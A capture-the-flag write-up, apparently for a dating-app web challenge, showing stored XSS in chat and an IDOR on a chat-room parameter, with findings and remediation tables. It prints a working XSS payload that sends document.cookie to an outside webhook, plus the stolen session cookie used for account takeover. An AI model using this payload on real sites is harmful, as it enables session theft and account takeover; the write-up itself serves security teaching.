# Attack Chain

```
└─► Register account → authenticated access
	 └─► Swipe + match → access to chat with another user
		  └─► Stored XSS in chat (intended) → <h1> rendered, HTML executes in victim browser
			   └─► <img onerror> fetch → document.cookie exfiltrated to our webhook
				    └─► renata session cookie stolen → cookie swap → logged in as renata → flag
						  └─► IDOR on rid (unintended) → ?rid=3 reveals another chat room → flag
```

# Table of Contents

- [Enumeration](#enumeration)
    - [Login Page](#login-page)
    - [Account Registration](#account-registration)
    - [Swipe Feature](#swipe-feature)
    - [Matches and Chat](#matches-and-chat)
- [Exploitation](#exploitation)
    - [Intended Path Stored XSS in Chat](#intended-path-stored-xss-in-chat)
    - [Unintended Path IDOR on the rid Parameter](#unintended-path-idor-on-the-rid-parameter)
- [Findings](#findings)
- [Remediation](#remediation)
- [Cleanup](#cleanup)

---
# Enumeration

## Login Page

We landed on the login form of a dating website.

![OnlyHacks - login default](Images/OnlyHacks%20-%20login%20default.png)

## Account Registration

We did not have any credentials, so we registered an account.

![OnlyHacks - register](Images/OnlyHacks%20-%20register.png)

## Swipe Feature

Once logged in, the application behaved like a typical dating app: profiles were displayed one at a time, and we could swipe left or right on each of them.

![OnlyHacks - swipe](Images/OnlyHacks%20-%20swipe.png)

## Matches and Chat

After swiping, a match appeared in the conversation tab.

![OnlyHacks - match](Images/OnlyHacks%20-%20match.png)

Opening it gave us access to a chat room where we could exchange messages with our match.

![OnlyHacks - chat](Images/OnlyHacks%20-%20chat.png)

# Exploitation

## Intended Path Stored XSS in Chat

Since the chat let us send messages to another user who would read them, we tested whether our input was rendered as HTML. We sent `<h1>test</h1>` in the chat, and it was rendered as an actual heading instead of being displayed as text.

![OnlyHacks - XSS test](Images/OnlyHacks%20-%20XSS%20test.png)

The input was reflected and interpreted in the recipient's browser, so this was a stored XSS. We could therefore run JavaScript in the context of any user reading our message and steal their session cookie.

We sent a payload that fired on image load error and exfiltrated the cookie to a webhook under our control:

```
<img src=x onerror='fetch("https://webhook.site/1d7c2168-4342-499f-acb5-e2cfa769897e?c=" + document.cookie)'>
```

When the other user's browser rendered the message, our webhook received their cookie:

![OnlyHacks - webhook success](Images/OnlyHacks%20-%20webhook%20success.png)

```
session=eyJ1c2VyIjp7ImlkIjoxLCJ1c2VybmFtZSI6IlJlbmF0YSJ9fQ.azQ0Ig._nvFZgzJi5tNXrJ4QQDzxUXnzOk
```

This was a Flask session cookie. Its payload decoded to `{"user":{"id":1,"username":"Renata"}}`, so we had captured the session of the user `renata` (user id 1). We replaced our own `session` cookie with this value in the browser, which logged us in as `renata` and gave us the flag.

![OnlyHacks - flag 2](Images/OnlyHacks%20-%20flag%202.png)

## Unintended Path IDOR on the rid Parameter

Looking at the URL of the chat room, we noticed a numeric parameter:

```
?rid=6
```

The value was a short integer that appeared to identify the chat room. This made it a good candidate for an Insecure Direct Object Reference (IDOR): if the server did not check that the logged-in user belonged to the requested room, changing the value would be enough to read other conversations.

We tested other values while keeping our own session:

|Request|Result|
|---|---|
|`?rid=6`|Our own conversation|
|`?rid=1`|Internal Server Error (500)|
|`?rid=3`|Another conversation, containing the flag|

The error on `rid=1` showed that the application did not handle this value properly, instead of returning a clean `403` or `404`. With `rid=3`, the server returned a conversation we were not supposed to access, which confirmed the missing authorization check and revealed the flag.

![OnlyHacks - flag 1](Images/OnlyHacks%20-%20flag%201.png)

> [!TIP]
> **Challenge Completed**

# Findings

|Finding|Severity|Impact|Remediation|
|---|---|---|---|
|Stored XSS in chat messages (CWE-79)|Critical|Any user's message is rendered as HTML in the recipient's browser, allowing session cookie theft and full account takeover|Encode output and/or sanitize HTML on display; set `HttpOnly` on the session cookie|
|IDOR on the `rid` parameter (CWE-639)|High|Any registered user can read other users' private conversations by changing an integer in the URL|Check server-side that the authenticated user is a participant of the requested room|
|Unhandled error on a `rid` value (CWE-755)|Low|The `500` response reveals that the input is not handled properly and helps an attacker distinguish between identifiers|Handle the exception and return the same generic response for missing and unauthorized rooms|

# Remediation

|Priority|Action|Details|
|---|---|---|
|1|Encode and sanitize chat output|Render user messages as text, not HTML; if rich content is required, sanitize with an allow-list (e.g. DOMPurify)|
|2|Harden the session cookie|Set `HttpOnly`, `Secure` and `SameSite` so a stolen cookie cannot be read from JavaScript and is harder to replay|
|3|Enforce object-level authorization|On every chat request (read and write), verify that the session user belongs to the room, and deny access by default|
|4|Handle errors consistently|Return an identical `404` whether the room does not exist or is not accessible to the user|
|5|Add a Content-Security-Policy|A strict CSP limits script execution and outbound requests, reducing the impact of any residual XSS|
|6|Use non-predictable identifiers|Replace sequential integers with UUIDv4, as defense in depth only: this does not replace the authorization check|

# Cleanup

|Item|Location|Action|
|---|---|---|
|Registered account|OnlyHacks application|Removed with the challenge instance once it was stopped|
|XSS payloads sent in chat|Chat room|Removed with the challenge instance once it was stopped|
|Exfiltrated session cookie|Our webhook.site endpoint|Endpoint abandoned; no longer valid once the instance was stopped|


<div align="center">
  <img src="Images/OnlyHacks%20-%20pwned.png" width="600" alt="OnlyHacks has been Pwned">
</div>
